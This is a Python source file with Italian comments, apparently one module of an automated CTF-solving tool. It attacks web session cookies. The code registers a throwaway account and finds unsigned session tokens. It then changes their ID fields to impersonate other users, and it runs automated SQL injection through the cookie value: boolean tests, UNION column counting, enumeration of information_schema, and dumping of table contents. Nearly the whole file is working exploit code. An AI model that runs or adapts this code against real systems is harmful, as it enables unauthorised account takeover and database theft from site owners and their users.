"""Unit di attacco ai cookie di sessione (Fase E), attiva a solve/aggressive.

Si procura una sessione (cookie fornito con --cookie, oppure auto-registrazione di
un account usa-e-getta + login), riconosce un token di sessione decodificabile e
**non firmato**, e lo attacca in modo deterministico: tampering dell'ID
(impersonazione) e SQLi nel valore del cookie. I flag sono validati da
`harvest_flags` (source==TARGET). Non distruttivo: una sola registrazione, attacchi
di sola lettura (GET), payload fissi.
"""

from __future__ import annotations

import base64
import json
import random
import re
import time
from urllib.parse import urljoin

from lampo.config import Level
from lampo.context import TargetKind
from lampo.harvest import harvest_flags
from lampo.provenance import Finding
from lampo.proxy import proxy_args
from lampo.token import Token, decode_token, encode_token, int_fields, set_field
from lampo.units import BaseUnit, register
from lampo.units.web_exploit import _parse_login_form

_REGISTER_RE = re.compile(
    r"""(?:href|action)\s*=\s*["']([^"']*(?:register|signup|sign[-_]?up)[^"']*)["']""",
    re.IGNORECASE,
)


def _parse_set_cookie(headers: str) -> dict[str, str]:
    jar: dict[str, str] = {}
    for line in (headers or "").splitlines():
        if line.lower().startswith("set-cookie:"):
            kv = line.split(":", 1)[1].strip().split(";", 1)[0]
            if "=" in kv:
                k, v = kv.split("=", 1)
                jar[k.strip()] = v.strip()
    return jar


def _parse_location(headers: str) -> str | None:
    for line in (headers or "").splitlines():
        if line.lower().startswith("location:"):
            return line.split(":", 1)[1].strip()
    return None


def _parse_cookie_string(s: str) -> dict[str, str]:
    jar: dict[str, str] = {}
    for part in (s or "").split(";"):
        part = part.strip()
        if "=" in part:
            k, v = part.split("=", 1)
            jar[k.strip()] = v.strip()
    return jar


def _cookie_header(jar: dict[str, str]) -> str:
    return "; ".join(f"{k}={v}" for k, v in jar.items())


def _find_register(html: str, base: str) -> str | None:
    m = _REGISTER_RE.search(html or "")
    return urljoin(base, m.group(1)) if m else None


def _target_cookie(jar: dict[str, str]) -> tuple[str, Token] | None:
    """Il cookie bersaglio da attaccare. Preferisce i token NON firmati (attaccabili)
    con un campo intero; un JWT firmato è l'ultima scelta (verrà solo segnalato)."""
    decoded: list[tuple[str, Token]] = []
    for name, val in jar.items():
        tok = decode_token(val)
        if tok is not None:
            decoded.append((name, tok))
    if not decoded:
        return None
    decoded.sort(key=lambda it: (it[1].signed, not int_fields(it[1].obj)))
    return decoded[0]


# Marker per la SQLi riflessa: uno per contare le colonne, due per delimitare il
# dato estratto nell'HTML (così lo si isola in modo deterministico).
_MARKER = "l4mpomark3r"
_PRE, _POST = "zzLAMPzz", "zzPMALzz"
_FLAGGY = ("flag", "secret", "ctf", "key", "token", "pass")


def _norm(text: str) -> str:
    return " ".join((text or "").split())


def _between(text: str, pre: str, post: str) -> str:
    i = (text or "").find(pre)
    if i == -1:
        return ""
    j = text.find(post, i + len(pre))
    return text[i + len(pre):j] if j != -1 else ""


def _reflected_list(text: str) -> list[str]:
    return [x for x in _between(text, _PRE, _POST).split(",") if x]


def _rank_flaggy(tables: list[str]) -> list[str]:
    return sorted(tables, key=lambda t: 0 if any(k in t.lower() for k in _FLAGGY) else 1)


def _auth_args(ctx) -> list[str]:
    """Header custom (--header) + basic-auth da --creds, come in web_probe."""
    args: list[str] = []
    for h in ctx.config.header or []:
        args += ["-H", h]
    if ctx.config.creds and ":" in ctx.config.creds:
        token = base64.b64encode(ctx.config.creds.encode()).decode()
        args += ["-H", f"Authorization: Basic {token}"]
    return args


def _curl(ctx, url: str, *, cookie: str | None = None, data: str | None = None) -> list[str]:
    """Comando curl con -i, contesto di autenticazione (--header/--creds) e proxy
    sempre applicati, così ogni richiesta (acquisizione e attacco) è coerente."""
    cmd = ["curl", "-s", "-i"]
    if data is not None:
        cmd += ["-d", data]
    cmd += [url, *_auth_args(ctx), *proxy_args("curl", ctx.config.proxy)]
    if cookie:
        cmd += ["--cookie", cookie]
    return cmd


def _body(text: str) -> str:
    """Il corpo di una risposta curl -i (scarta gli header, che variano per Date/
    Set-Cookie e falserebbero il confronto boolean)."""
    for sep in ("\r\n\r\n", "\n\n"):
        i = (text or "").find(sep)
        if i != -1:
            return text[i + len(sep):]
    return text or ""


@register
class CookieAttackUnit(BaseUnit):
    """Attacco ai cookie di sessione: token non firmato → tampering ID + SQLi."""

    category = "web"
    cost = 4
    label = "Attacco cookie"
    description = "Token di sessione non firmato: impersonazione (ID) e SQLi nel cookie."

    def matches(self, ctx) -> int | None:
        if ctx.config.level == Level.SAFE:
            return None
        if ctx.target.kind is TargetKind.URL or ctx.config.url:
            return 7
        if ctx.target.kind in (TargetKind.IP, TargetKind.HOST):
            return 5
        return None

    def _base_url(self, ctx) -> str:
        if ctx.config.url:
            return ctx.config.url
        if ctx.target.kind is TargetKind.URL:
            return ctx.target.raw
        port = f":{ctx.config.port}" if ctx.config.port else ""
        return f"http://{ctx.target.raw}{port}/"

    async def _acquire_session(self, ctx) -> tuple[dict[str, str], str] | None:
        base = self._base_url(ctx)
        # Ramo "cookie fornito": l'utente punta --url/--path alla pagina autenticata.
        if ctx.config.cookie:
            jar = _parse_cookie_string(ctx.config.cookie)
            endpoint = urljoin(base, ctx.config.path) if ctx.config.path else base
            return (jar, endpoint) if jar else None

        landing = await ctx.runner.run(_curl(ctx, base), timeout=60)
        if landing.missing:
            return None
        login = _parse_login_form(landing.stdout)
        reg_url = _find_register(landing.stdout, base)
        if not login or not reg_url:
            return None  # senza registrazione non possiamo procurarci una sessione

        user = f"lampo_{random.randint(100000, 999999)}"
        pw = f"Lampo_{random.randint(100000, 999999)}"
        body = f"{login['user_field']}={user}&{login['pass_field']}={pw}"
        await ctx.runner.run(_curl(ctx, reg_url, data=body + "&register="), timeout=60)

        login_url = urljoin(base, login["action"])
        res = await ctx.runner.run(_curl(ctx, login_url, data=body + "&login="), timeout=60)
        if res.missing:
            return None
        jar = _parse_set_cookie(res.stdout)
        if not jar:
            return None
        loc = _parse_location(res.stdout)
        endpoint = urljoin(base, loc) if loc else base
        return jar, endpoint

    async def _tamper(self, ctx, jar, name, tok, endpoint) -> list[Finding]:
        """Impersonazione (BOLA): varia i campi interi del token su un insieme fisso
        di valori e cerca un flag nelle risposte autenticate. Si ferma al primo flag.
        """
        seen: set[str] = set()
        for field in int_fields(tok.obj):
            cur = tok.obj[field]
            for c in [0, 1, 2, 3, 4, 5, 6, 7, 8, cur - 1, cur + 1]:
                if c == cur:
                    continue
                mutated = encode_token(set_field(tok, field, c))
                if mutated in seen:
                    continue
                seen.add(mutated)
                j = dict(jar)
                j[name] = mutated
                cmd = _curl(ctx, endpoint, cookie=_cookie_header(j))
                res = await ctx.runner.run(cmd, timeout=60)
                if res.missing:
                    return []
                got = harvest_flags(ctx, res.stdout, "cookie", cmd)
                if got:
                    return got
        return []

    async def _inject(self, ctx, jar, name, tok, field, payload, endpoint):
        """Inietta `payload` nel campo del cookie, scarica l'endpoint, ritorna
        (stdout, cmd) oppure None se curl è assente."""
        j = dict(jar)
        j[name] = encode_token(set_field(tok, field, payload))
        cmd = _curl(ctx, endpoint, cookie=_cookie_header(j))
        res = await ctx.runner.run(cmd, timeout=60)
        return None if res.missing else (res.stdout, cmd)

    async def _sqli(self, ctx, jar, name, tok, endpoint) -> list[Finding]:
        """SQLi nel valore del cookie: conferma boolean, trova le colonne con una
        UNION riflessa, poi enumera `information_schema` e fa il dump; i flag sono
        validati da harvest_flags. Payload fissi (deterministico, non distruttivo)."""
        findings: list[Finding] = []
        for field in int_fields(tok.obj):
            cur = tok.obj[field]
            rt = await self._inject(ctx, jar, name, tok, field, f"{cur} AND 1=1", endpoint)
            rf = await self._inject(ctx, jar, name, tok, field, f"{cur} AND 1=2", endpoint)
            if rt is None or rf is None:
                return findings
            boolean_diff = _norm(_body(rt[0])) != _norm(_body(rf[0]))

            cols = 0
            for n in range(1, 7):
                sel = ",".join(f"'{_MARKER}'" if i == 0 else "NULL" for i in range(n))
                r = await self._inject(ctx, jar, name, tok, field, f"-1 UNION SELECT {sel}", endpoint)
                if r is None:
                    return findings
                if _MARKER in r[0]:
                    cols = n
                    break
            if not cols and not boolean_diff:
                continue

            findings.append(Finding(
                value=f"SQLi nel cookie non firmato: campo {field} del cookie {name} iniettabile",
                category="meta", tool="cookie", command="", output_ref=None,
                rationale="il valore del cookie finisce in una query SQL senza sanitizzazione",
                source="META", ts=time.time(),
            ))
            if not cols:
                continue  # iniettabile ma non riflessa: niente estrazione UNION in v1

            def union(expr: str, frm: str = "") -> str:
                parts = [expr if i == 0 else "NULL" for i in range(cols)]
                q = f"-1 UNION SELECT {','.join(parts)}"
                return q + (f" FROM {frm}" if frm else "")

            wrap = f"concat('{_PRE}',{{}},'{_POST}')"
            rtabs = await self._inject(ctx, jar, name, tok, field, union(
                wrap.format("group_concat(table_name)"),
                "information_schema.tables WHERE table_schema=database()"), endpoint)
            if rtabs is None:
                return findings
            for table in _rank_flaggy(_reflected_list(rtabs[0])):
                rcols = await self._inject(ctx, jar, name, tok, field, union(
                    wrap.format("group_concat(column_name)"),
                    f"information_schema.columns WHERE table_name='{table}'"), endpoint)
                if rcols is None:
                    return findings
                col_names = _reflected_list(rcols[0])
                if not col_names:
                    continue
                dump = "group_concat(" + ",0x3a,".join(col_names) + ")"
                rd = await self._inject(ctx, jar, name, tok, field, union(dump, table), endpoint)
                if rd is None:
                    return findings
                got = harvest_flags(ctx, rd[0], "cookie", rd[1])
                if got:
                    return findings + got
        return findings

    async def run(self, ctx) -> list[Finding]:
        sess = await self._acquire_session(ctx)
        if sess is None:
            return []
        jar, endpoint = sess
        target = _target_cookie(jar)
        if target is None:
            return []
        name, tok = target

        if tok.signed:
            return [Finding(
                value=f"cookie di sessione firmato (non attaccato): {name}",
                category="meta", tool="cookie", command="", output_ref=None,
                rationale="token firmato: manomissione/iniezione non praticabili senza il segreto",
                source="META", ts=time.time(),
            )]

        findings: list[Finding] = [Finding(
            value=f"cookie di sessione non firmato: {name}={json.dumps(tok.obj, separators=(',', ':'))}",
            category="meta", tool="cookie", command="", output_ref=None,
            rationale="token decodificabile e non firmato: manomettibile/iniettabile",
            source="META", ts=time.time(),
        )]

        if int_fields(tok.obj):
            flags = await self._tamper(ctx, jar, name, tok, endpoint)
            findings += flags
            if any(f.category == "flag" for f in flags):
                return findings
            findings += await self._sqli(ctx, jar, name, tok, endpoint)
        return findings
